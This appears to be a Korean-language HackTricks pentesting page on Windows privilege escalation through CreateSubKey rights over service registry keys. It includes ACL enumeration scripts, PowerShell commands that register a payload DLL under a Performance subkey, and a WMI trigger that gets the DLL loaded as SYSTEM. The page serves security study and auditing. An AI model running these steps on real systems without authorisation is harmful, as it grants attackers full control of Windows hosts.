# <span class="translation-source-anchor" id="appenddataaddsubdirectory-permission-over-service-registry"></span>서비스 레지스트리의 AppendData/AddSubdirectory 권한

{{#include ../../banners/hacktricks-training.md}}

**원문 게시물은** [**https://itm4n.github.io/windows-registry-rpceptmapper-eop/**](https://itm4n.github.io/windows-registry-rpceptmapper-eop/)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="summary"></span>요약

서비스 레지스트리 키에 **`Create Subkey`** / **`AppendData/AddSubdirectory`** 권한만 있어도 여전히 유용한 권한 상승 단서입니다. 일반적으로 `ImagePath`, `ServiceDll` 또는 기존 값을 직접 덮어쓸 **수는 없지만** , 다음 위치에 **`Performance`** 하위 키를 만들 수는 있습니다:

- **`HKLM\SYSTEM\CurrentControlSet\Services\RpcEptMapper`**
- **`HKLM\SYSTEM\CurrentControlSet\Services\Dnscache`**
- 토큰에 **`KEY_CREATE_SUB_KEY`** 권한이 있는 그 밖의 모든 **`HKLM\SYSTEM\CurrentControlSet\Services\<service>`** 키

핵심은 Windows가 레거시 **PerfLib V1** 등록 모델을 여전히 지원한다는 점입니다. 서비스에 **`Performance`** 하위 키가 있으면 성능 카운터 소비자가 데이터를 요청할 때 Windows가 그 위치의 DLL을 로드할 수 있습니다.

Microsoft 문서에 따르면 최소 등록 항목은 다음과 같습니다:<sup>[[1]](#references)</sup>

```text
HKLM\SYSTEM\CurrentControlSet\Services\<service>\Performance
  Library = C:\Path\payload.dll
  Open    = OpenPerfData
  Collect = CollectPerfData
  Close   = ClosePerfData
```

공격 관점에서 얻을 교훈은 다음과 같습니다. **`CreateSubKey` 권한만 얻고 `SetValue` 권한은 얻지 못했다는 이유만으로 서비스 레지스트리 취약점 발견을 무시하지 마세요**.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="why-this-is-enough-for-code-execution"></span>이것만으로 코드 실행이 가능한 이유

이러한 서비스에는 기본적으로 `Performance` 하위 키가 **없는** 경우가 많으므로, 필요한 권한은 **`KEY_CREATE_SUB_KEY`** 입니다. 키가 만들어지고 `Library`/`Open`/`Collect`/`Close`가 포함되면, 어떤 **성능 카운터 소비자**든 DLL 로드를 유발할 수 있습니다.<sup>[[3]](#references)</sup>

몇 가지 중요한 세부 사항:

- **`Library`** 값은 **DLL의 전체 경로**를 지정할 수 있습니다.
- DLL은 **`OpenPerfData`**, **`CollectPerfData`**, **`ClosePerfData`** 를 내보내고 `ERROR_SUCCESS`를 반환해야 합니다.
- 코드는 **소비자의 컨텍스트**에서 실행되며, **취약한 서비스 프로세스 자체에서 실행되는 것은 아닐 수도 있습니다**.
- 일반적인 `RpcEptMapper` / `Dnscache` 사례에서는 **WMI 성능 쿼리**로 인해 **`wmiprvse.exe`** 가 **`NT AUTHORITY\SYSTEM`** 권한으로 DLL을 로드할 수 있습니다.

이 권한이 초기 분석에서 쉽게 놓치는 이유는 부모 서비스 키가 "완전히 쓰기 가능"하지는 않지만, 여전히 악용할 수 있기 때문입니다.

## <span class="translation-source-anchor" id="quick-enumeration"></span>빠른 열거

**AccessChk**를 사용한 수동 확인:

```bash
accesschk.exe -k -w hklm\system\currentcontrolset\services\rpceptmapper
accesschk.exe -k -w hklm\system\currentcontrolset\services\dnscache
```

서비스 키에 **`CreateSubKey`** 권한이 있는 낮은 권한의 주체를 찾는 PowerShell 예시:

```powershell
Get-ChildItem HKLM:\SYSTEM\CurrentControlSet\Services | ForEach-Object {
  $weak = (Get-Acl $_.PSPath).Access | Where-Object {
    $_.AccessControlType -eq 'Allow' -and
    ($_.RegistryRights -band [System.Security.AccessControl.RegistryRights]::CreateSubKey) -eq [System.Security.AccessControl.RegistryRights]::CreateSubKey -and
    $_.IdentityReference -match 'Users|Authenticated Users|INTERACTIVE|Network Configuration Operators'
  }
  if ($weak) {
    [pscustomobject]@{Service=$_.PSChildName; Principals=($weak.IdentityReference -join ', '); Rights=($weak.RegistryRights -join '; ')}
  }
}
```

유용한 도구:

- **PrivescCheck**: `Get-ModifiableRegistryPath`는 이 유형의 문제를 찾아내기 위해 특별히 만들어졌습니다.<sup>[[3]](#references)</sup>
- **SharpUp**: `SharpUp.exe audit ModifiableServiceRegistryKeys`
- **Perfusion**: 레거시 취약 대상에서 DLL 드롭, `Performance` 등록, WMI 트리거, 토큰 복제 및 정리를 자동화합니다(예: `Perfusion.exe -c cmd -i -k Dnscache`).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="abuse-flow"></span>악용 절차

`Performance` 하위 키를 만들고 필요한 값을 설정합니다:<sup>[[3]](#references)</sup>

```powershell
$svc = 'RpcEptMapper' # or Dnscache / NetBT / another vulnerable service
$k = "HKLM:\SYSTEM\CurrentControlSet\Services\$svc\Performance"
New-Item $k -Force | Out-Null
New-ItemProperty $k -Name Library -Value "$pwd\payload.dll" -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Open -Value 'OpenPerfData' -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Collect -Value 'CollectPerfData' -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Close -Value 'ClosePerfData' -PropertyType String -Force | Out-Null
```

그런 다음 **권한이 높은** 성능 소비자를 트리거합니다. 대표적인 예로 `Win32_Perf*` 클래스를 대상으로 하는 WMI 쿼리가 있습니다:<sup>[[3]](#references)</sup>

```powershell
powershell.exe -NoProfile -Command "Get-WmiObject -List | Where-Object { $_.Name -like 'Win32_Perf*' } | Out-Null"
```

운영 참고 사항:

- **`perfmon.exe`** 를 실행하면 카운터 등록이 올바른지 확인할 수 있지만, 일반적으로 DLL은 **자신의 사용자 컨텍스트**에서만 로드됩니다.
- 실제 LPE를 수행하려면 **권한이 높은** 소비자(예: **WMI**)를 트리거합니다.
- 직접 익스플로잇을 작성하는 경우 DLL 내부에서 `cmd.exe`를 바로 생성하면 대개 **세션 0**에서 셸이 실행됩니다. `Perfusion`은 공격자의 세션에서 일시 중단 상태로 생성한 프로세스에 권한이 높은 토큰을 복제하여 이 문제를 해결합니다.<sup>[[4]](#references)</sup>
- 대상 소비자와 DLL 아키텍처를 일치시키세요(**x64 시스템에서는 x64**).

## <span class="translation-source-anchor" id="version-notes--recent-developments"></span>버전 참고 사항 / 최근 동향

과거 기본 제공 약한 키는 다음과 같았습니다:<sup>[[4]](#references)</sup>

- **Windows 7 / Windows Server 2008 R2**: `RpcEptMapper` 및 `Dnscache`
- **윈도우 8 / 윈도우 서버 2012**: `RpcEptMapper`

`Perfusion`에 따르면 **2021년 4월** 업데이트로 업데이트된 **Windows 8 / Windows Server 2012**에서 손쉬운 악용 경로가 제거되었지만, **Windows 7 / Windows Server 2008 R2**는 **`Dnscache`** 를 통해 여전히 악용할 수 있었습니다.<sup>[[4]](#references)</sup>

이 원시 기능은 **과거에만 해당하는 것이 아닙니다**. **2025년 1월**, Microsoft는 **`Network Configuration Operators`** 그룹 구성원이 **`Dnscache`** 및 **`NetBT`** 아래에 하위 키를 만들 수 있었던 관련 AD DS 문제를 패치했습니다. 또한 동일한 **Performance 카운터 DLL 등록** 아이디어를 재사용하면 지원되는 시스템에서 **SYSTEM** 권한을 얻을 수 있었습니다.<sup>[[2]](#references)</sup>

따라서 현대적인 교훈은 일반적입니다. 권한이 낮은 주체에 **`CreateSubKey`** 권한이 **`HKLM\SYSTEM\CurrentControlSet\Services\<service>`** 에 있는 경우, 해당 발견 사항을 무시하기 전에 **`Performance`** 하위 키만으로 충분한지 확인하세요.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Microsoft Learn - 애플리케이션의 성능 키 만들기](https://learn.microsoft.com/en-us/windows/win32/perfctrs/creating-the-applications-performance-key)
- [2] [BirkeP - Active Directory 도메인 서비스 권한 상승 취약성(CVE-2025-21293)](https://birkep.github.io/posts/Windows-LPE/)
- [3] [itm4n - Windows RpcEptMapper 서비스의 안전하지 않은 레지스트리 권한을 이용한 권한 상승](https://itm4n.github.io/windows-registry-rpceptmapper-eop/)
- [4] [itm4n - Perfusion (RpcEptMapper 레지스트리 키 권한 취약점 익스플로잇)](https://github.com/itm4n/Perfusion)

{{#include ../../banners/hacktricks-training.md}}
